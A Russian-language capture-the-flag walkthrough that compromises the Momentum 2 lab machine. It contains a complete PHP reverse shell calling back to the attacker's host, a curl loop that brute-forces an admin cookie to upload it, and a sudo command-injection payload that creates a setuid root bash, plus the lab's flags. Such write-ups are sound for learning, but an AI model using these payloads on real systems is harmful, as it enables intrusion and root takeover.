Цель - Найти все флаги(получить права доступа пользователя root)(сложность: Medium/Hard)

Решение:

1.Найдём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.10

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.10 -oN Momentum_2_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-31 06:18 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Initiating ARP Ping Scan at 06:18
  Scanning 10.0.2.10 [1 port]
  Completed ARP Ping Scan at 06:18, 0.04s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 06:18
  Completed Parallel DNS resolution of 1 host. at 06:18, 2.01s elapsed
  Initiating SYN Stealth Scan at 06:18
  Scanning 10.0.2.10 [65535 ports]
  Discovered open port 80/tcp on 10.0.2.10
  Discovered open port 22/tcp on 10.0.2.10
  Completed SYN Stealth Scan at 06:18, 7.68s elapsed (65535 total ports)
  Initiating Service scan at 06:18
  Scanning 2 services on 10.0.2.10
  Completed Service scan at 06:18, 6.02s elapsed (2 services on 1 host)
  NSE: Script scanning 10.0.2.10.
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.26s elapsed
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.01s elapsed
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Nmap scan report for 10.0.2.10
  Host is up (0.00029s latency).
  Not shown: 65533 closed tcp ports (reset)
  PORT   STATE SERVICE VERSION
  22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
  | ssh-hostkey: 
  |   2048 02:32:8e:5b:27:a8:ea:f2:fe:11:db:2f:57:f4:11:7e (RSA)
  |   256 74:35:c8:fb:96:c1:9f:a0:dc:73:6c:cd:83:52:bf:b7 (ECDSA)
  |_  256 fc:4a:70:fb:b9:7d:32:89:35:0a:45:3d:d9:8b:c5:95 (ED25519)
  80/tcp open  http    Apache httpd 2.4.38 ((Debian))
  |_http-title: Momentum 2 | Index 
  | http-methods: 
  |_  Supported Methods: GET POST OPTIONS HEAD
  |_http-server-header: Apache/2.4.38 (Debian)
  MAC Address: 08:00:27:3C:CC:7B (Oracle VirtualBox virtual NIC)
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Initiating NSE at 06:18
  Completed NSE at 06:18, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 16.43 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.Заходим на 80й порт:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/325540e3-c395-4a10-a15e-90b9b51a4373" />
Я попробовал скачать эти изображения и найти в них какую-то скрытую информацию, но особо ничего полезного не нашёл.

4.Пробрутим директории этого сайта:
```bash
  sudo gobuster dir --url http://10.0.2.10/ --wordlist /usr/share/wordlists/dirb/common.txt -x txt,php,log,bmp,html,bak,php.bak -k
```
```bash
  ===============================================================
  Gobuster v3.8.2
  by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
  ===============================================================
  [+] Url:                     http://10.0.2.10/
  [+] Method:                  GET
  [+] Threads:                 10
  [+] Wordlist:                /usr/share/wordlists/dirb/common.txt
  [+] Negative Status codes:   404
  [+] User Agent:              gobuster/3.8.2
  [+] Extensions:              bak,php.bak,txt,php,log,bmp,html
  [+] Timeout:                 10s
  ===============================================================
  Starting gobuster in directory enumeration mode
  ===============================================================
  .hta                 (Status: 403) [Size: 274]
  .hta.log             (Status: 403) [Size: 274]
  .hta.html            (Status: 403) [Size: 274]
  .hta.bak             (Status: 403) [Size: 274]
  .hta.txt             (Status: 403) [Size: 274]
  .hta.php.bak         (Status: 403) [Size: 274]
  .hta.php             (Status: 403) [Size: 274]
  .hta.bmp             (Status: 403) [Size: 274]
  .htaccess.php        (Status: 403) [Size: 274]
  .htaccess.log        (Status: 403) [Size: 274]
  .htaccess.txt        (Status: 403) [Size: 274]
  .htaccess            (Status: 403) [Size: 274]
  .htaccess.bmp        (Status: 403) [Size: 274]
  .htaccess.html       (Status: 403) [Size: 274]
  .htaccess.php.bak    (Status: 403) [Size: 274]
  .htaccess.bak        (Status: 403) [Size: 274]
  .htpasswd.txt        (Status: 403) [Size: 274]
  .htpasswd            (Status: 403) [Size: 274]
  .htpasswd.bmp        (Status: 403) [Size: 274]
  .htpasswd.log        (Status: 403) [Size: 274]
  .htpasswd.php        (Status: 403) [Size: 274]
  .htpasswd.html       (Status: 403) [Size: 274]
  .htpasswd.bak        (Status: 403) [Size: 274]
  .htpasswd.php.bak    (Status: 403) [Size: 274]
  ajax.php             (Status: 200) [Size: 0]
  ajax.php.bak         (Status: 200) [Size: 357]
  css                  (Status: 301) [Size: 304] [--> http://10.0.2.10/css/]
  dashboard.html       (Status: 200) [Size: 513]
  img                  (Status: 301) [Size: 304] [--> http://10.0.2.10/img/]
  index.html           (Status: 200) [Size: 1428]
  index.html           (Status: 200) [Size: 1428]
  js                   (Status: 301) [Size: 303] [--> http://10.0.2.10/js/]
  manual               (Status: 301) [Size: 307] [--> http://10.0.2.10/manual/]
  server-status        (Status: 403) [Size: 274]
  Progress: 36904 / 36904 (100.00%)
  ===============================================================
  Finished
  ===============================================================
```

5.Из выделенных ссылок, ничего кроме http://10.0.2.10/js/ интересного нету. А, перейдя по этой ссылке мы видим:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/80cc6f17-44d2-4c45-94c9-ca9505b93217" />
Из содержимого этой директории, можно понять, что где-то на сайте есть UploadFile

6.Из невыделенных директорий нас привлекает только dashboard.html и ajax.php.bak(обе 200 и у обеих есть какой-то вес). Посмотрим их:
http://10.0.2.10/dashboard.html
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/e5580b1a-b1db-4191-8996-ee59f614230b" />
А вот и наш Upload

7.Пробуем загрузить туда наш php реверс шелл:
```php
    <?php
  set_time_limit(0);
  $VERSION = "1.0";
  $ip = '10.0.2.15';
  $port = 9001;
  $chunk_size = 1400;
  $write_a = null;
  $error_a = null;
  $shell = 'uname -a; w; id; /bin/sh -i';
  $daemon = 0;
  $debug = 0;
  
  if (function_exists('pcntl_fork')) {
      $pid = pcntl_fork();
      if ($pid == -1) {
          exit(1);
      }
      if ($pid) {
          exit(0);
      }
      if (posix_setsid() == -1) {
          exit(1);
      }
      $daemon = 1;
  } else {
  }
  
  umask(0);
  
  $sock = fsockopen($ip, $port, $errno, $errstr, 30);
  if (!$sock) {
      exit(1);
  }
  
  $descriptorspec = array(
     0 => array("pipe", "r"),
     1 => array("pipe", "w"),
     2 => array("pipe", "w")
  );
  
  $process = proc_open($shell, $descriptorspec, $pipes);
  
  if (!is_resource($process)) {
      exit(1);
  }
  
  stream_set_blocking($pipes[0], 0);
  stream_set_blocking($pipes[1], 0);
  stream_set_blocking($pipes[2], 0);
  stream_set_blocking($sock, 0);
  
  while (1) {
      if (feof($sock)) {
          break;
      }
      if (feof($pipes[1])) {
          break;
      }
      $read_a = array($sock, $pipes[1], $pipes[2]);
      $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);
  
      if (in_array($sock, $read_a)) {
          $input = fread($sock, $chunk_size);
          fwrite($pipes[0], $input);
      }
      if (in_array($pipes[1], $read_a)) {
          $input = fread($pipes[1], $chunk_size);
          fwrite($sock, $input);
      }
      if (in_array($pipes[2], $read_a)) {
          $input = fread($pipes[2], $chunk_size);
          fwrite($sock, $input);
      }
  }
  
  fclose($sock);
  foreach ($pipes as $pipe) {
      fclose($pipe);
  }
  proc_close($process);
  ?>
```
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/c6c67559-b63a-4124-8a73-d60f2e84281a" />
Ага, проблема. Наш шелл просто не загружается

8.Не забываем про наш ajax.php.bak. Смотрим, что там:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/8fae42ba-d153-4575-9d23-e9202d4fa36f" />
Ага, а вот видимо и правило по которому можно отправить шелл конкретных форматов. Условием является отправление файла под нужным cookie, ещё и с незнакомым нам последним символом. Тогда, напишем специальный скрипт конкретно для этой задачи и, после того как мы его запустим, нужно будет найти директорию, в которой сохранится наш шелл, чтобы понимать откуда его открыть:
```bash
  for letter in {A..Z}; do
      cookie="admin=&G6u@B6uDXMq&Ms$letter"
      response=$(curl -s -X POST http://10.0.2.10/ajax.php \
          -b "$cookie" \
          -F "secure=val1d" \
          -F "file=@rev2.php" \
          -F "submit=Upload")
      echo "Trying $letter: $response"
      if [ "$response" == "1" ]; then
          echo "SUCCESS! Cookie: $cookie"
          break
      fi
  done
```
```bash
  Trying A: 0
  Trying B: 0
  Trying C: 0
  Trying D: 0
  Trying E: 0
  Trying F: 0
  Trying G: 0
  Trying H: 0
  Trying I: 0
  Trying J: 0
  Trying K: 0
  Trying L: 0
  Trying M: 0
  Trying N: 0
  Trying O: 0
  Trying P: 0
  Trying Q: 0
  Trying R: 1
  SUCCESS! Cookie: admin=&G6u@B6uDXMq&MsR
```
Отлично, а теперь попробуем ещё пробрутить наш сайт более обширным списком:
```bash
  sudo gobuster dir --url http://10.0.2.10/ --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,log,bmp,html,bak -k
```
```bash
  ===============================================================
  Gobuster v3.8.2
  by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
  ===============================================================
  [+] Url:                     http://10.0.2.10/
  [+] Method:                  GET
  [+] Threads:                 10
  [+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
  [+] Negative Status codes:   404
  [+] User Agent:              gobuster/3.8.2
  [+] Extensions:              txt,php,log,bmp,html,bak
  [+] Follow Redirect:         true
  [+] Timeout:                 10s
  ===============================================================
  Starting gobuster in directory enumeration mode
  ===============================================================
  index.html           (Status: 200) [Size: 1428]
  img                  (Status: 200) [Size: 1302]
  css                  (Status: 200) [Size: 928]
  ajax.php             (Status: 200) [Size: 0]
  manual               (Status: 200) [Size: 626]
  js                   (Status: 200) [Size: 925]
  dashboard.html       (Status: 200) [Size: 513]
  Progress: 31974 / 1543913 (2.07%)[ERROR] error on word gd.html: timeout occurred during the request
  [ERROR] error on word ib.php: timeout occurred during the request
  owls                 (Status: 200) [Size: 734]
  Progress: 369512 / 1543906 (23.93%)
```
Вот мы и нашли новую директорию /owls. Перейдём туда:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/eafe4e17-2816-4b3e-b63e-9057399d4079" />
Бинго! Мы нашли место, откуда можно запустить наш шелл
(не нужно обращать внимание на второй шелл - я экспериментировал)

9.Теперь, перед запуском rev2.php нужно не забыть включить на нашей атакующей машине слушатель порта, которого мы указали в скрипте:
```bash
  nc -lvnp 9001
```
После этого запускаем шелл и наблюдаем в своём терминале(Ну я сразу после этого ещё провел небольшие проверки на векторы повышений привелегий):
```bash
  listening on [any] 9001 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.10] 35500
  Linux momentum2 4.19.0-16-amd64 #1 SMP Debian 4.19.181-1 (2021-03-19) x86_64 GNU/Linux
   07:12:24 up  1:06,  0 users,  load average: 0.00, 0.08, 0.30
  USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
  /bin/sh: 0: can't access tty; job control turned off
  $ id
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
  $ whoami
  www-data
  $ sudo -l
  
  We trust you have received the usual lecture from the local System
  Administrator. It usually boils down to these three things:
  
      #1) Respect the privacy of others.
      #2) Think before you type.
      #3) With great power comes great responsibility.
  
  sudo: no tty present and no askpass program specified
  $ find / -perm -4000 -type f 2>/dev/null
  /usr/bin/gpasswd
  /usr/bin/chfn
  /usr/bin/mount
  /usr/bin/umount
  /usr/bin/chsh
  /usr/bin/newgrp
  /usr/bin/sudo
  /usr/bin/su
  /usr/bin/passwd
  /usr/lib/openssh/ssh-keysign
  /usr/lib/dbus-1.0/dbus-daemon-launch-helper
  /usr/lib/eject/dmcrypt-get-device
```

10.Осматриваем место для хранения аккаунтов(/home). И заглядываем в директорию пользователя athena:
```bash
  www-data@momentum2:/$ cd /home
  cd /home
  www-data@momentum2:/home$ ls
  ls
  athena  team-tasks
  www-data@momentum2:/home$ ls -la
  ls -la
  total 16
  drwxr-xr-x  4 root   root   4096 May 27  2021 .
  drwxr-xr-x 18 root   root   4096 May 25  2021 ..
  drwxr-xr-x  3 athena athena 4096 May 27  2021 athena
  drwxr-xr-x  2 root   root   4096 May 27  2021 team-tasks
  www-data@momentum2:/home$ cd athena     
  cd athena
  www-data@momentum2:/home/athena$ ls
  ls
  password-reminder.txt  user.txt
  www-data@momentum2:/home/athena$ cat password-reminder.txt
  cat password-reminder.txt
  password : myvulnerableapp[Asterisk]
  www-data@momentum2:/home/athena$ cat user.txt
  cat user.txt
  /                         \
  ~ Momentum 2 ~ User Owned ~
  \                         /
  
  ---------------------------------------------------
  FLAG : 4WpJT9qXoQwFGeoRoFBEJZiM2j2Ad33gWipzZkStMLHw
  ---------------------------------------------------
```
О, мы нашли и 1й флаг и, по-видимому пароль от пользователя athena к ssh подключению.([Asterisk] - это обозначение того, что на месте этого, в пароле должна стоять *)

11.Подключемся по ssh к системе:
```bash
  ssh athena@10.0.2.10                                                                                                                                     
  The authenticity of host '10.0.2.10 (10.0.2.10)' can't be established.
  ED25519 key fingerprint is: SHA256:aVUkKd3or0Ml25d7E6p9nRDjyvlHUFPmrhZnutzxW80
  This key is not known by any other names.
  Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
  Warning: Permanently added '10.0.2.10' (ED25519) to the list of known hosts.
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  athena@10.0.2.10's password: 
  Linux momentum2 4.19.0-16-amd64 #1 SMP Debian 4.19.181-1 (2021-03-19) x86_64
  
  The programs included with the Debian GNU/Linux system are free software;
  the exact distribution terms for each program are described in the
  individual files in /usr/share/doc/*/copyright.
  
  Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
  permitted by applicable law.
  Last login: Thu May 27 18:12:57 2021 from 10.0.2.15
  athena@momentum2:~$ id
  uid=1000(athena) gid=1000(athena) groups=1000(athena),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev),111(bluetooth)
  athena@momentum2:~$ whoami
  athena
```

12.Проверим векторы повышения привелегий:
```bash
  athena@momentum2:~$ sudo -l
  Matching Defaults entries for athena on momentum2:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
  
  User athena may run the following commands on momentum2:
      (root) NOPASSWD: /usr/bin/python3 /home/team-tasks/cookie-gen.py
  athena@momentum2:~$ cat /home/team-tasks/cookie-gen.py
  import random
  import os
  import subprocess
  
  print('~ Random Cookie Generation ~')
  print('[!] for security reasons we keep logs about cookie seeds.')
  chars = '@#$ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefgh'
  
  seed = input("Enter the seed : ")
  random.seed = seed
  
  cookie = ''
  for c in range(20):
      cookie += random.choice(chars)
  
  print(cookie)
  
  cmd = "echo %s >> log.txt" % seed
  subprocess.Popen(cmd, shell=True)
```
Нашли исполняемый файл, который по сути своей:
```bash
  1.Генерирует случайную строку (cookie) длиной 20 символов из заданного набора
  2.Принимает пользовательский ввод (seed) для инициализации генератора случайных чисел
  3.Записывает ввод в лог через системную команду echo, что создаёт уязвимость command injection, так как ввод не экранируется и выполняется в оболочке shell
  4.Запускается от root через sudo без пароля, что позволяет выполнить произвольные команды с правами суперпользователя
```
В связи с этим, выполняем такие действия:
```bash
  athena@momentum2:/$ sudo /usr/bin/python3 /home/team-tasks/cookie-gen.py
  ~ Random Cookie Generation ~
  [!] for security reasons we keep logs about cookie seeds.
  Enter the seed : $(cp /bin/bash /tmp/root_bash && chmod 4755 /tmp/root_bash)
  BTYPggPIKeG$$NKILLcJ
  athena@momentum2:/$ /tmp/root_bash -p
  root_bash-5.0# whoami
  root
  root_bash-5.0# id
  uid=1000(athena) gid=1000(athena) euid=0(root) groups=1000(athena),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev),111(bluetooth)
```
И вот мы root, осталось только найти последний флаг:
```bash
  root_bash-5.0# cd /
  root_bash-5.0# ls
  bin  boot  dev  etc  home  initrd.img  initrd.img.old  lib  lib32  lib64  libx32  log.txt  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var  vmlinuz  vmlinuz.old
  root_bash-5.0# cd root
  root_bash-5.0# ls
  root.txt
  root_bash-5.0# cat root.txt
  //                    \\
  }  Rooted - Momentum 2 {
  \\                    //
  
  ---------------------------------------------------
  FLAG : 4bRQL7jaiFqK45dVjC2XP4TzfKizgGHTMYJfSrPEkezG
  ---------------------------------------------------
  
  
  by Alienum with <3
```
Вот мы и нашли главный флаг)
